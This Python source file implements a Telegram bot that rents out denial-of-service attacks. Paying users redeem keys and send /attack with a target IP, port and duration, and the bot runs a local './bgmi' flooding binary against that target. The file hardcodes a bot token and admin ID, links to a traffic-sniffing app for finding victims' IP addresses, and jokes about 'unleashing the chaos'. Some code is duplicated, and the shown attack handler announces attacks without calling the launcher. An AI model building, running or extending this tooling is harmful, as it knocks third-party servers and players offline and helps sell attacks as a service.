import os
import telebot
import json
import requests
import logging
import time
from datetime import datetime, timedelta
import certifi
import random
from subprocess import Popen
from threading import Thread
import asyncio
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import pytz

loop = asyncio.get_event_loop()

TOKEN = '7534397071:AAHTn3o52Eh0YVu_syJGEjp86IvkfjU4Dfc'
USER_DATA_FILE = "user_data.json"
KEYS_FILE = "keys.json"
MUTED_USERS_FILE = "muted_users.json"
USER_ATTEMPTS_FILE = "user_attempts.json"
logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)

bot = telebot.TeleBot(TOKEN)
REQUEST_INTERVAL = 1

LOG_FILE = "log.txt" 
ADMIN_ID = "7154971116"

blocked_ports = [8700, 10000, 10001, 10002, 20000, 443, 17500, 9031, 20002, 20001]

ongoing_attacks = {}

tz = pytz.timezone('Asia/Kolkata')

if not os.path.exists(USER_DATA_FILE):
    with open(USER_DATA_FILE, "w") as file:
        json.dump({}, file)

if not os.path.exists(MUTED_USERS_FILE):
    with open(MUTED_USERS_FILE, "w") as file:
        json.dump({}, file)

if not os.path.exists(USER_ATTEMPTS_FILE):
    with open(USER_ATTEMPTS_FILE, "w") as file:
        json.dump({}, file)

if not os.path.exists(KEYS_FILE):
    with open(KEYS_FILE, "w") as file:
        json.dump({}, file)
def load_user_attempts():
    with open(USER_ATTEMPTS_FILE, "r") as file:
        return json.load(file)

def save_user_attempts(attempts):
    with open(USER_ATTEMPTS_FILE, "w") as file:
        json.dump(attempts, file, indent=4)
        
def load_muted_users():
    with open(MUTED_USERS_FILE, "r") as file:
        return json.load(file)

def save_muted_users(muted_users):
    with open(MUTED_USERS_FILE, "w") as file:
        json.dump(muted_users, file, indent=4)

def load_users():
    with open(USER_DATA_FILE, "r") as file:
        data = json.load(file)
        return data if isinstance(data, list) else []  

def load_users():
    with open(USER_DATA_FILE, "r") as file:
        data = json.load(file)
        return data if isinstance(data, list) else []

def save_users(users):
    with open(USER_DATA_FILE, "w") as file:
        json.dump(users, file, indent=4)

def get_user(user_id):
    users = load_users()
    return next((user for user in users if user["user_id"] == user_id), None)
    
def load_keys():

    with open(KEYS_FILE, "r") as file:
        return json.load(file)

def save_keys(keys):

    with open(KEYS_FILE, "w") as file:
        json.dump(keys, file, indent=4)

def store_redeemed_user(user_id, username, valid_until):
    users = load_users()
    logging.debug(f"Loaded users: {users}")

    if not isinstance(users, list):  
        logging.error("Loaded users data is not a list. Resetting to an empty list.")
        users = []

    user = next((u for u in users if u["user_id"] == user_id), None)

    if user:
        user["valid_until"] = valid_until.strftime("%Y-%m-%d")
        user["plan"] = 1
    else:
        users.append({
    "user_id": user_id,
    "username": username or "Unknown",
    "plan": 1, 
    "valid_until": valid_until.strftime("%Y-%m-%d"),
    "access_count": 0,
})

    logging.debug(f"Updated users: {users}")
    save_users(users)

def log_command(user_id, target, port, time):
    user_info = bot.get_chat(user_id)
    username = "@" + user_info.username if user_info.username else f"UserID: {user_id}"
    
    with open(LOG_FILE, "a") as file:
        file.write(f"UserID: {user_id}\n")
        file.write(f"Username: {username}\n")
        file.write(f"Target: {target}\n")
        file.write(f"Port: {port}\n")
        file.write(f"Time: {time} seconds\n\n")

def clear_logs():
    try:
        with open(LOG_FILE, "r+") as file:
            if file.read() == "":
                response = "Logs are already cleared. No data found."
            else:
                file.truncate(0)
                response = "Logs cleared successfully."
    except FileNotFoundError:
        response = "No logs found to clear."
    return response

@bot.message_handler(commands=['logs'])
def show_recent_logs(message):
    user_id = str(message.chat.id)
    if user_id == ADMIN_ID:
        if os.path.exists(LOG_FILE) and os.stat(LOG_FILE).st_size > 0:
            try:
                with open(LOG_FILE, "rb") as file:
                    bot.send_document(message.chat.id, file)
            except FileNotFoundError:
                bot.reply_to(message, "No logs found.")
        else:
            bot.reply_to(message, "No logs found.")
    else:
        bot.reply_to(message, "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*")

@bot.message_handler(commands=['clearlogs'])
def clear_logs_command(message):
    user_id = str(message.chat.id)
    if user_id == ADMIN_ID:
        response = clear_logs()
    else:
        response = (
            "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*"
        )
    bot.reply_to(message, response)

@bot.message_handler(commands=['remove'])
def remove_user_command(message):
    if message.from_user.id != int(ADMIN_ID):
        bot.reply_to(message, 
            "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*", 
            parse_mode="Markdown")
        return

    users = load_users()
    if not users:
        bot.reply_to(message, "📋 No approved users found to remove.", parse_mode="Markdown")
        return

    markup = InlineKeyboardMarkup()
    for user in users:
        button = InlineKeyboardButton(
            text=f"{user.get('username', 'Unknown')} (ID: {user['user_id']})",
            callback_data=f"remove_{user['user_id']}"
        )
        markup.add(button)

    bot.reply_to(message, "📋 Select a user to remove:", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('remove_'))
def handle_remove_user(call):
    if call.from_user.id != int(ADMIN_ID):
        bot.answer_callback_query(call.id, "🚫 Access Denied!")
        return

    user_id_to_remove = int(call.data.split('_')[1])
    users = load_users()
    updated_users = [user for user in users if user['user_id'] != user_id_to_remove]

    if len(users) == len(updated_users):
        bot.answer_callback_query(call.id, "⚠️ User not found!")
        return

    save_users(updated_users)

    bot.edit_message_text(
        chat_id=call.message.chat.id,
        message_id=call.message.message_id,
        text=f"✅ User with ID `{user_id_to_remove}` has been removed successfully.",
        parse_mode="Markdown"
    )

    try:
        bot.send_message(
            user_id_to_remove,
            "🚫 *Your account has been removed and deleted.*\n"
            "💬 *If you believe this is a mistake, please contact the admin.*",
            parse_mode="Markdown",
            reply_markup=create_inline_keyboard()
        )
    except Exception as e:
        logging.error(f"Failed to notify user {user_id_to_remove}: {e}")

@bot.message_handler(commands=['mylogs'])
def show_command_logs(message):
    user_id = str(message.from_user.id)
    try:
        with open(LOG_FILE, "r") as file:
            logs = file.readlines() 
            user_logs = []
            for i in range(len(logs)):
                if f"UserID: {user_id}" in logs[i]:
                    user_logs.append(logs[i])
                    if i + 1 < len(logs):
                        user_logs.append(logs[i + 1])
                    if i + 2 < len(logs):
                        user_logs.append(logs[i + 2])
                    if i + 3 < len(logs):
                        user_logs.append(logs[i + 3])
                    user_logs.append("\n")
            if user_logs:
                response = "Your Command Logs:\n" + "".join(user_logs)
            else:
                response = "No Command Logs Found For You."
    except FileNotFoundError:
        response = "No command logs found."
    
    bot.reply_to(message, response)
        
async def start_asyncio_thread():
    asyncio.set_event_loop(loop)
    await start_asyncio_loop()

async def start_asyncio_loop():
    while True:
        now = datetime.now()
        for message_id, (chat_id, target_ip, target_port, duration, end_time, user_id) in list(ongoing_attacks.items()):
            remaining_time = int((end_time - now).total_seconds())
            if remaining_time > 0:
                try:
                    bot.edit_message_reply_markup(
                        chat_id=chat_id,
                        message_id=message_id,
                        reply_markup=create_time_left_button(remaining_time)
                    )
                except Exception as e:
                    logging.error(f"Error updating message: {e}")
            else:
                try:
                    bot.edit_message_text(
                        chat_id=chat_id,
                        message_id=message_id,
                        text=f"*✅ Attack Finished! ✅\n\n📡 Host: {target_ip}\n👉 Port: {target_port}*",
                        parse_mode='Markdown',
                        reply_markup=create_inline_keyboard()
                    )
                    forward_attack_finished_message(chat_id, user_id, target_ip, target_port)
                except Exception as e:
                    logging.error(f"Error updating message: {e}")
                ongoing_attacks.pop(message_id, None)
        await asyncio.sleep(1)

async def run_attack_command_async(message_id, chat_id, target_ip, target_port, duration):
    process = await asyncio.create_subprocess_shell(f"./bgmi {target_ip} {target_port} {duration} 877")
    await process.communicate()

    bot.edit_message_text(
        chat_id=chat_id,
        message_id=message_id,
        text=f"*✅ Attack Finished! ✅*\n"
             f"*The attack on {target_ip}:{target_port} has finished successfully.*\n"
             f"*Thank you for using our service!*",
        parse_mode='Markdown',
        reply_markup=create_inline_keyboard()
    )
    
    ongoing_attacks.pop(message_id, None)

def create_inline_keyboard():
    keyboard = InlineKeyboardMarkup()
    button = InlineKeyboardButton(text="OWNER", url="https://t.me/arqamnabi")
    keyboard.add(button)
    return keyboard

def create_time_left_button(remaining_time):
    keyboard = InlineKeyboardMarkup()
    button = InlineKeyboardButton(text="Time remaining", callback_data=f"time_remaining_{remaining_time}")
    keyboard.add(button)
    return keyboard

@bot.message_handler(commands=['users'])
def list_approved_users(message):
    if message.from_user.id != int(ADMIN_ID):
        bot.reply_to(message, 
            "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*")
        return

    users = load_users()
    approved_users = [u for u in users if u["plan"] > 0]

    if not approved_users:
        bot.send_message(message.chat.id, "No approved users found.")
        return

    user_list = "Approved Users:\n"
    for user in approved_users:
        user_list += f"User ID: {user['user_id']}, Plan: {user['plan']}, Valid Until: {user.get('valid_until', 'N/A')}\n"

    bot.send_message(message.chat.id, user_list)

@bot.message_handler(commands=['gen'])
def generate_key(message):
    if message.from_user.id != int(ADMIN_ID):
        bot.reply_to(message, "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*", parse_mode="Markdown")
        return

    try:
        _, uses, duration = message.text.split()
        uses = int(uses)
        time_unit = duration[-1]
        time_value = int(duration[:-1])

        if time_unit == 'h':
            validity = datetime.now(tz) + timedelta(hours=time_value)
        elif time_unit == 'd':
            validity = datetime.now(tz) + timedelta(days=time_value)
        elif time_unit == 'm':
            validity = datetime.now(tz) + timedelta(minutes=time_value)
        else:
            bot.reply_to(message, "⚠️ Invalid duration format. Use `1h`, `1d`, or `1m`.", parse_mode="Markdown")
            return

        key = f"ARQAM-{random.randint(100000, 999999)}"
        keys = load_keys()
        keys[key] = {
            "uses": uses,
            "valid_until": validity.isoformat()
        }
        save_keys(keys)

        bot.reply_to(message, f"✅ Key Generated:\n🔑 `{key}`\n🕒 Valid Until: `{validity}`\n👥 Max Uses: `{uses}`", parse_mode="Markdown")
    except Exception as e:
        logging.error(f"Error generating key: {e}")
        bot.reply_to(message, "⚠️ Error generating key. Use `/gen <uses> <duration>` (e.g., `/gen 5 1d`).", parse_mode="Markdown")

@bot.message_handler(commands=['redeem'])
def redeem_key(message):
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.reply_to(message, "⚠️ Invalid format. Use `/redeem <key>`.", parse_mode="Markdown")
            return

        _, key = parts
        keys = load_keys()

        if key not in keys:
            bot.reply_to(message, "❌ Invalid key. Please try again.", parse_mode="Markdown")
            return

        key_data = keys[key]

        if key_data["uses"] <= 0:
            bot.reply_to(message, "❌ Key has been fully used. Please try another.", parse_mode="Markdown")
            return

        valid_until = datetime.fromisoformat(key_data["valid_until"])
        if datetime.now(tz) > valid_until:
            bot.reply_to(message, "❌ Key has expired. Please try another.", parse_mode="Markdown")
            return

        store_redeemed_user(message.from_user.id, message.from_user.username, valid_until)

        keys[key]["uses"] -= 1
        if keys[key]["uses"] == 0:
            del keys[key]
        save_keys(keys)

        bot.reply_to(message, f"✅ Key Redeemed Successfully!\n🕒 Valid Until: `{valid_until.strftime('%Y-%m-%d %H:%M:%S')}`", parse_mode="Markdown")

    except Exception as e:
        logging.error(f"Error redeeming key: {e}")
        bot.reply_to(message, "⚠️ Error redeeming key. Use `/redeem <key>`.", parse_mode="Markdown")

def store_redeemed_user(user_id, username, valid_until):
    users = load_users()
    user = next((u for u in users if u["user_id"] == user_id), None)

    if user:
        user["valid_until"] = valid_until.strftime("%Y-%m-%d")
        user["plan"] = 1
    else:
        users.append({
            "user_id": user_id,
            "username": username or "Unknown",
            "plan": 1,
            "valid_until": valid_until.strftime("%Y-%m-%d"),
            "access_count": 0,
        })

    save_users(users)

@bot.message_handler(commands=['broadcast'])
def broadcast_message(message):
    if message.from_user.id != int(ADMIN_ID):
        bot.reply_to(message, 
            "🚫 *Access Denied!*\n"
            "❌ *You don't have the required permissions to use this command.*\n"
            "💬 *Please contact the bot owner if you believe this is a mistake.*")
        return

    msg = bot.reply_to(message, "Please send the message you want to broadcast to all users:")
    bot.register_next_step_handler(msg, send_broadcast)

def send_broadcast(message):
    broadcast_text = message.text
    if not broadcast_text:
        bot.reply_to(message, "Broadcast message cannot be empty.")
        return

    users = load_users()
    for user in users:
        try:
            bot.send_message(user["user_id"], broadcast_text)
        except Exception as e:
            logging.error(f"Failed to send message to {user['user_id']}: {e}")

    bot.reply_to(message, "Message has been broadcasted to all users successfully.")


@bot.message_handler(commands=['attack'])
def handle_attack_command(message):
    user_id = message.from_user.id
    chat_id = message.chat.id

    try:
        users = load_users()
        user_data = next((u for u in users if u["user_id"] == user_id), None)

        if not user_data or user_data['plan'] == 0:
            bot.send_message(chat_id, 
                "🚫 *Access Denied!*\n"
                "❌ *You don't have the required permissions to use this command.*\n"
                "💬 *Please contact the bot owner if you believe this is a mistake.*", 
                parse_mode='Markdown', reply_markup=create_inline_keyboard())
            return

        bot.send_message(chat_id, 
            "*Enter the target IP, port, and duration (in seconds) separated by spaces. \nE.g. - 167.67.25 6296 60*", 
            parse_mode='Markdown', reply_markup=create_inline_keyboard())
        bot.register_next_step_handler(message, process_attack_command)
    except Exception as e:
        logging.error(f"Error in attack command: {e}")

def process_attack_command(message):
    try:
        user_id = message.from_user.id
        chat_id = message.chat.id
        
        muted_users = load_muted_users()
        if str(user_id) in muted_users:
            mute_until = datetime.fromisoformat(muted_users[str(user_id)])
            if datetime.now() < mute_until:
                bot.send_message(
                    chat_id,
                    f"🚫 *You are currently muted until {mute_until.strftime('%Y-%m-%d %H:%M:%S')}.*\n"
                    "❌ You cannot perform any attack actions during this time.",
                    parse_mode='Markdown'
                )
                return
            else:
                del muted_users[str(user_id)]
                save_muted_users(muted_users)

        user_attempts = load_user_attempts()

        args = message.text.split()
        if len(args) != 3:
            bot.send_message(chat_id, 
                "*Error in command\nPlease try again with the correct format.*", 
                parse_mode='Markdown', reply_markup=create_inline_keyboard())
            return

        target_ip, target_port, duration = args[0], int(args[1]), int(args[2])

        user_key = f"{user_id}:{target_ip}:{target_port}"
        if user_key not in user_attempts:
            user_attempts[user_key] = 0

        user_attempts[user_key] += 1
        save_user_attempts(user_attempts)

        if user_attempts[user_key] > 3:
            mute_duration = 30
            mute_until = datetime.now() + timedelta(minutes=mute_duration)
            muted_users[str(user_id)] = mute_until.isoformat()
            save_muted_users(muted_users)

            bot.send_message(
                chat_id,
                f"🚫 *You have been muted for {mute_duration} minutes!* 🚫\n"
                f"Reason: Too many repeated attacks on {target_ip}:{target_port}.",
                parse_mode='Markdown'
            )
            return

        if target_port in blocked_ports:
            bot.send_message(chat_id, 
                f"*Port {target_port} is blocked. \nPlease use a different port.*", 
                parse_mode='Markdown', reply_markup=create_inline_keyboard())
            return

        bot.send_message(
            chat_id,
            f"*❌ Attack started ❌\n\n📡 Host : {target_ip}\n👉 Port : {target_port}\n⏰ Duration : {duration} seconds*",
            parse_mode='Markdown',
            reply_markup=create_inline_keyboard()
        )

    except Exception as e:
        logging.error(f"Error in processing attack command: {e}")

async def clear_user_attempts():
    while True:
        logging.info("Clearing user attempts...")
        with open(USER_ATTEMPTS_FILE, "w") as file:
            json.dump({}, file)
        await asyncio.sleep(1800)

def start_asyncio_thread():
    asyncio.set_event_loop(loop)
    loop.run_until_complete(start_asyncio_loop())

async def start_asyncio_loop():
    asyncio.create_task(clear_user_attempts())
    while True:
        await asyncio.sleep(1) 

@bot.message_handler(commands=['info'])
def info_command(message):
    user_id = message.from_user.id
    users = load_users()
    user_data = next((u for u in users if u["user_id"] == user_id), None)

    if user_data:
        plan = user_data.get('plan', 'N/A')
        valid_until = user_data.get('valid_until', 'N/A')
        response = (f"👤 *Your Account Information:*\n"
                    f"📋 *Plan:* `{plan}`\n"
                    f"📅 *Valid Until:* `{valid_until}`\n"
                    f"✅ *You are authorized to use this bot.*")
    else:
        response = "❌ *No account information found. Please contact the admin.*"

    bot.send_message(message.chat.id, response, parse_mode='Markdown')


@bot.message_handler(commands=['admin'])
def welcome_plan(message):
    user_name = message.from_user.first_name
    response = f'''{user_name}, Admin Commands Are Here!!:

/add <userId> : Add a User.
/remove <userid> : Remove a User.
/users : Authorized Users List.
/logs : All Users Logs.
/broadcast : Broadcast a Message.
/clearlogs : Clear The Logs File.
    '''
    keyboard = InlineKeyboardMarkup()
    button = InlineKeyboardButton(text="Owner", url="https://t.me/arqamnabi")
    keyboard.add(button)
    
    bot.reply_to(message, response, reply_markup=keyboard)

@bot.message_handler(commands=['help'])
def help_command(message):
    bot.send_message(message.chat.id, "*🌟 Welcome to the Ultimate Command Center!*\n\n"
                 "*Here’s what you can do:* \n"
                 "1. *`/attack` - ⚔️ Launch a powerful attack and show your skills!*\n"
                 "2. *`/info` - 👤 Check your account info and stay updated.*\n"
                 "3. *`/owner` - 📞 Get in touch with the mastermind behind this bot!*\n"
                 "4. *`/canary` - 🦅 Grab the latest Canary version for cutting-edge features.*\n"
                 "5. *`/mylogs` - 📜 shows logs user attacks with timestamps and types, enabling viewing, deletion, and summary reporting.*\n\n"              
                   "6. *`/id` - 📜 Get your telegram id. Easy for getting approval.*\n\n"
                 "*💡 Got questions? Don't hesitate to ask! Your satisfaction is our priority!*", parse_mode='Markdown', reply_markup=create_inline_keyboard())

@bot.message_handler(commands=['owner'])
def owner_command(message):
    bot.send_message(message.chat.id, "*Owner - @arqamnabi*", parse_mode='Markdown', reply_markup=create_inline_keyboard())

@bot.message_handler(commands=['canary'])
def canary_command(message):
    response = ("*📥 Download the HttpCanary APK Now! 📥*\n\n"
                "*🔍 Track IP addresses with ease and stay ahead of the game! 🔍*\n"
                "*💡 Utilize this powerful tool wisely to gain insights and manage your network effectively. 💡*\n\n"
                "*Choose your platform:*")

    markup = InlineKeyboardMarkup()
    button1 = InlineKeyboardButton(
        text="📱 𝗗𝗼𝘄𝗻𝗹𝗼𝗮𝗱 𝗙𝗼𝗿 𝗔𝗻𝗱𝗿𝗼𝗶𝗱 📱",
        url="https://t.me/arqamcanary/2")
    button2 = InlineKeyboardButton(
        text="🍎 𝗗𝗼𝘄𝗻𝗹𝗼𝗮𝗱 𝗳𝗼𝗿 𝗶𝗢𝗦 🍎",
        url="https://apps.apple.com/in/app/surge-5/id1442620678")

    markup.add(button1)
    markup.add(button2)

    try:
        bot.send_message(message.chat.id,
                         response,
                         parse_mode='Markdown',
                         reply_markup=markup)
    except Exception as e:
        logging.error(f"Error while processing /canary command: {e}")

@bot.message_handler(commands=['id'])
def id_command(message):
    user_id = message.from_user.id
    bot.send_message(message.chat.id, f"Your Telegram ID: `{user_id}`", parse_mode='Markdown')

@bot.message_handler(commands=['start'])
def start_message(message):
    bot.send_message(message.chat.id, "*WELCOME! \n\nTo launch an attack, use the /attack command followed by the target host and port.\n\nFor example: After /attack enter IP port duration.\n\nMake sure you have the target in sight before unleashing the chaos!\n\nIf you're new here, check out the /help command to see what else I can do for you.\n\nRemember, with great power comes great responsibility. Use it wisely... or not! 😈*", parse_mode='Markdown', reply_markup=create_inline_keyboard())

@bot.callback_query_handler(func=lambda call: call.data.startswith('time_remaining_'))
def handle_time_remaining_callback(call):
    remaining_time = int(call.data.split('_')[-1])
    bot.answer_callback_query(call.id, f"Time remaining: {remaining_time} seconds")
if __name__ == "__main__":
    asyncio_thread = Thread(target=start_asyncio_thread, daemon=True)
    asyncio_thread.start()

    logging.info("BOT HAS BEEN STARTED")
    while True:
        try:
            bot.polling(none_stop=True, interval=1)
        except Exception as e:
            logging.error(f"An error occurred while polling: {e}")
            time.sleep(5)


